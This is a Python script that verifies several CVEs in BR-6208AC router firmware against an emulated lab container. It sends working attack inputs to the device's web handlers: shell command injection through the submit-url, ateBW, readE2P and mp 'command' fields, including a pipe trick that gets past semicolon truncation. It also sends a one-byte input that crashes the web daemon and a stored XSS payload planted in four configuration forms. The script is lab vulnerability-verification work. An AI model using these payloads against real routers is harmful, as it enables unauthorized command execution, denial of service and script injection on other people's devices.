#!/usr/bin/env python3
"""Batch verification of the other BR-6208AC CVEs that name v1.32.

One container, one case at a time; each case asserts something specific enough
that it cannot pass by accident:

  command injection  -> a file is created (or uid=0 printed) by a command we
                        supplied, proving system() ran our bytes
  crash              -> webs logs SIGSEGV and the supervisor restarts it, and a
                        control request with the same field left empty does NOT
  stored XSS         -> the payload comes back off the page byte-for-byte,
                        unescaped, and sits between <td>...</td>

Deliberately NOT asserted: the CVE descriptions' stated mechanisms where the
binary disagrees. Two of them name a stack buffer overflow; the binary shows a
write into read-only .rodata and a command-injection path. The row says what
the binary does, and the report explains the divergence.
"""
import argparse
import os
import re
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

XSS = "<img src=x onerror=alert(1)>"
LAN_IF, LAN_ADDR, LAN_MASK = "br0", "192.168.2.1", "255.255.255.0"


class NoProxy(urllib.request.ProxyHandler):
    def __init__(self):
        super().__init__({})

OPENER = urllib.request.build_opener(NoProxy)


def _exec(container, cmd, timeout=60):
    r = subprocess.run(["docker", "exec", container, "sh", "-c", cmd],
                       capture_output=True, text=True, timeout=timeout)
    return (r.stdout or "") + (r.stderr or "")


def prepare(container):
    """Network + runtime prerequisites some handlers need.

    br0 must exist WITH an address: the port-forward / QoS / virtual-server
    validators ioctl(SIOCGIFADDR,"br0") and treat every address as
    out-of-subnet when the interface is missing. A bare `ip link add dummy`
    is not enough -- the address has to be assigned for the check to pass.
    """
    out = _exec(container,
                "busybox ip link add %s type dummy 2>/dev/null; "
                "busybox ip addr add %s/24 dev %s 2>/dev/null; "
                "busybox ip link set %s up 2>/dev/null; "
                "busybox ip addr show %s 2>/dev/null | grep -c 'inet %s'"
                % (LAN_IF, LAN_ADDR, LAN_IF, LAN_IF, LAN_IF, LAN_ADDR))
    return (out or "0").strip().splitlines()[-1] != "0"


def post(target, path, fields, timeout=25):
    data = urllib.parse.urlencode(fields).encode()
    req = urllib.request.Request("http://%s%s" % (target, path), data=data,
                                 method="POST")
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        with OPENER.open(req, timeout=timeout) as f:
            return f.status, f.read().decode("latin1", "replace")
    except urllib.error.HTTPError as e:
        return e.code, (e.read() or b"").decode("latin1", "replace")
    except Exception:                                        # noqa: BLE001
        return 0, ""


def get(target, path, timeout=25):
    try:
        with OPENER.open("http://%s%s" % (target, path), timeout=timeout) as f:
            return f.status, f.read().decode("latin1", "replace")
    except urllib.error.HTTPError as e:
        return e.code, (e.read() or b"").decode("latin1", "replace")
    except Exception:                                        # noqa: BLE001
        return 0, ""


def alive(target, page="/inter_dnsproxy.asp"):
    for _ in range(3):
        st, _ = get(target, page, timeout=6)
        if st == 200:
            return True
        time.sleep(1)
    return False


def err(html):
    """The firmware error token, if the handler refused. showText(OK) is the
    dismiss button on every error page and is not an error name."""
    if "ERR_MSG" not in html:
        return None
    names = [n for n in re.findall(r"showText\((\w+)\)", html) if n != "OK"]
    return ",".join(names) or "unknown"


def in_td(html, needle):
    i = html.find(needle)
    if i < 0:
        return False
    head, tail = html[max(0, i - 80):i], html[i + len(needle):i + len(needle) + 40]
    return ">" in head and "</td>" in tail[:20] and not re.search(
        r'(value|title|alt)\s*=\s*["\'][^"\']*$', head)


def ctx(html, needle, w=130):
    i = html.find(needle)
    return html[max(0, i - w):i + w].replace("\n", " ") if i >= 0 else ""


# ------------------------------------------------------------------ cases
def case_formaccept(a):
    """CVE-2026-108916 -- submit-url handed straight to system()."""
    marker = "/tmp/acc_%d" % int(time.time() % 100000)
    st, _ = post(a.target, "/goform/formAccept",
                 {"submit-url": "touch %s" % marker})
    hit = marker.replace("/tmp", "/fw/var") in _exec(a.container, "ls %s 2>/dev/null"
                                                      % marker.replace("/tmp", "/fw/var"))
    return [("exploit", "submit-url='touch ...' runs on the device",
             "HTTP %s, file_created=%s" % (st, hit), "file_created=True", hit)]


def _wlanmp(a, field):
    """CVE-2026-108915 (ateBW) / 108918 (readE2P): every handler field is
    sprintf'd into `/bin/rftest_old.sh <23 args>` and handed to system().

    The shipped firmware has NO /bin/rftest_old.sh (only rftest.sh). That does
    not blunt the bug: command substitution inside an argument is performed by
    the shell BEFORE it tries to exec the script, so `$(...)` runs regardless.
    The test therefore relies on that substitution alone and installs nothing —
    measured on a pristine container.
    """
    base = {"ateFunc": "1", "ateGain": "0", "ateTxCount": "0", "ateChan": "1",
            "ateRate": "0", "ateMacID": "", "e2pTxPower1": "",
            "ateTxFreqOffset": "", "ateMode": "0", "ateBW": "0",
            "ateAntenna": "0", "readE2P": "", "submit-url": "/wl_mp.asp"}

    missing = "No such file" in _exec(a.container, "ls /fw/bin/rftest_old.sh 2>&1")
    rows = [("setup", "/bin/rftest_old.sh absent from the shipped firmware",
             "absent=%s" % missing, "absent=True (injection must not need it)",
             missing)]

    hit = "/tmp/wmp_%d" % int(time.time() % 100000)
    _exec(a.container, "rm -f %s" % hit.replace("/tmp", "/fw/var"))
    st, _ = post(a.target, "/goform/formWlanMP", dict(base, **{field: "$(touch %s)" % hit}))
    made = "No such file" not in _exec(a.container, "ls %s 2>&1" % hit.replace("/tmp", "/fw/var"))
    rows.append(("exploit", "%s='$(touch ...)' is expanded and executed" % field,
                 "HTTP %s, file_created=%s" % (st, made), "file_created=True", made))
    return rows


def case_wlanmp_atebw(a):
    return _wlanmp(a, "ateBW")


def case_wlanmp_reade2p(a):
    return _wlanmp(a, "readE2P")


def case_xss(a, cid, path, page, fields, needle):
    st, body = post(a.target, path, fields)
    e = err(body)
    rows = [("exploit", "%s accepted" % path,
             "HTTP %s, %s" % (st, e or "no error"), "no firmware error",
             e is None)]
    gs, html = get(a.target, page)
    present = needle in html
    rows.append(("exploit", "payload readable back off %s" % page,
                 "HTTP %s, present=%s" % (gs, present), "present=True", present))
    if present:
        print("  echo: %s" % ctx(html, needle)[:150])
    tbl = in_td(html, needle) if present else False
    rows.append(("exploit", "payload sits inside <td>, unescaped",
                 "in_td=%s" % tbl, "in_td=True", tbl))
    esc = any(s in html for s in ("&lt;img", "&quot;", "&#60;"))
    rows.append(("control", "value is not HTML-escaped",
                 "escaped=%s" % esc, "escaped=False", not esc))
    return rows


def case_survey_crash(a):
    """CVE-2026-108914 -- ifname strcpy'd into .rodata at 0x4aeae0.

    The description says buffer overflow. It is not: the destination is a
    constant address inside the read-only text segment, so ONE byte kills it.
    The control (field present but empty) proves the crash needs a non-empty
    value and is not just the handler dying on any POST.
    """
    st, _ = post(a.target, "/goform/formWlSiteSurvey",
                 {"ifname": "", "refresh": "1"})
    surv = alive(a.target)
    rows = [("control", "ifname empty -> handler returns without crashing",
             "HTTP %s, alive=%s" % (st, surv), "alive=True", surv)]

    segv0 = _exec(a.container,
                  'grep -ac "caught SIGSEGV" /var/log/br6208-boot.log 2>/dev/null || echo 0')
    before = int((segv0 or "0").strip().splitlines()[-1] or 0)

    st, _ = post(a.target, "/goform/formWlSiteSurvey",
                 {"ifname": "x", "refresh": "1"})
    time.sleep(5)
    segv1 = _exec(a.container,
                  'grep -ac "caught SIGSEGV" /var/log/br6208-boot.log 2>/dev/null || echo 0')
    after = int((segv1 or "0").strip().splitlines()[-1] or 0)
    rows.append(("exploit", "ifname='x' (1 byte) kills the daemon",
                 "SIGSEGV count %d -> %d" % (before, after), "increased",
                 after > before))
    rows.append(("info", "mechanism: strcpy to 0x4aeae0, inside R+X .rodata",
                 "not a length overflow", "informational; record says overflow",
                 True))
    return rows


def case_mp(a):
    """CVE-2026-122051 -- /goform/mp builds /bin/rftest.sh <command> and calls
    system(). A ';' is truncated, so the working form is a pipeline:
    `aa | <cmd>` leaves the redirect and the command as the last element."""
    marker = "/tmp/mp_%d" % int(time.time() % 100000)
    st, _ = post(a.target, "/goform/mp", {"command": "aa | touch %s" % marker})
    hit = marker.replace("/tmp", "/fw/var") in _exec(
        a.container, "ls %s 2>/dev/null" % marker.replace("/tmp", "/fw/var"))
    rows = [("exploit", "command='aa | touch ...' executes",
             "HTTP %s, file_created=%s" % (st, hit), "file_created=True", hit)]
    # The semicolon is the documented truncation, so it must NOT work.
    _exec(a.container, "rm -f /fw/var/mp_semi")
    post(a.target, "/goform/mp", {"command": "aa ; touch /tmp/mp_semi"})
    semi = _exec(a.container, "ls /fw/var/mp_semi 2>/dev/null")
    rows.append(("control", "';' is truncated, the tail does not run",
                 "semicolon_executed=%s" % bool(semi.strip()),
                 "semicolon_executed=False", not semi.strip()))
    return rows


CASES = {
    "CVE-2026-122051": lambda a: case_mp(a),
    "CVE-2026-108916": lambda a: case_formaccept(a),
    "CVE-2026-108918": lambda a: case_wlanmp_reade2p(a),
    "CVE-2026-108915": lambda a: case_wlanmp_atebw(a),
    "CVE-2026-108914": lambda a: case_survey_crash(a),
    "CVE-2026-108934": lambda a: case_xss(
        a, "108934", "/goform/formUrlb", "/fw_urlblock.asp",
        {"URLB": XSS, "addURLB": "Add", "filtermode": "0", "enabled2": "ON",
         "isApply": "", "iqsetupclose": "1", "submit-url": "/fw_urlblock.asp"},
        XSS),
    "CVE-2026-108935": lambda a: case_xss(
        a, "108935", "/goform/formPortFw", "/adv_portforward.asp",
        {"comment": XSS, "addPortFw": "Add", "ip": "192.168.2.50",
         "fromPort": "8080", "toPort": "8080", "protocol": "1",
         "enabled": "ON", "iqsetupclose": "1",
         "submit-url": "/adv_portforward.asp"},
        XSS),
    "CVE-2026-116227": lambda a: case_xss(
        a, "116227", "/goform/formVirtualSv", "/adv_virtserver.asp",
        {"comment": XSS, "addPortFw": "Add", "ip": "192.168.2.61",
         "fromPort": "8091", "toPort": "8091", "protocol": "1",
         "enabled": "ON", "iqsetupclose": "1",
         "submit-url": "/adv_virtserver.asp"},
        XSS),
    "CVE-2026-108936": lambda a: case_xss(
        a, "108936", "/goform/formQoS", "/qos.asp",
        {"ruleName": XSS, "addQos": "Add", "configWan": "1",
         "sourType": "1", "sourMac": "001122334455", "maxup": "512",
         "maxdown": "512", "isEnabled": "1", "enabled1": "1",
         "enabled2": "1", "iqsetupclose": "1", "submit-url": "/qos.asp"},
        XSS),
}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--target", default="127.0.0.1:8640")
    ap.add_argument("-c", "--container", default="lab1")
    ap.add_argument("-k", "--case", action="append", default=None,
                    help="run only these CVEs (repeatable)")
    a = ap.parse_args()

    lan = prepare(a.container)
    print("setup: br0 %s/24 present=%s\n" % (LAN_ADDR, lan))

    todo = a.case or list(CASES)
    summary = []
    for cid in todo:
        if cid not in CASES:
            print("unknown case %s" % cid); continue
        print("=" * 96)
        print(cid)
        try:
            rows = CASES[cid](a)
        except Exception as e:                               # noqa: BLE001
            print("  !! raised: %s" % e)
            summary.append((cid, "ERROR"))
            continue
        print("  %-9s %-52s %-26s %s" % ("kind", "check", "observed", "verdict"))
        for kind, check, obs, _exp, ok in rows:
            print("  %-9s %-52s %-26s %s"
                  % (kind, check, obs[:26], "OK" if ok else "MISMATCH"))
        summary.append((cid, "PASS" if all(r[4] for r in rows) else "FAIL"))

    print("\n" + "=" * 96)
    for cid, v in summary:
        print("%-20s %s" % (cid, v))
    return 0 if all(v == "PASS" for _, v in summary) else 1


if __name__ == "__main__":
    sys.exit(main())
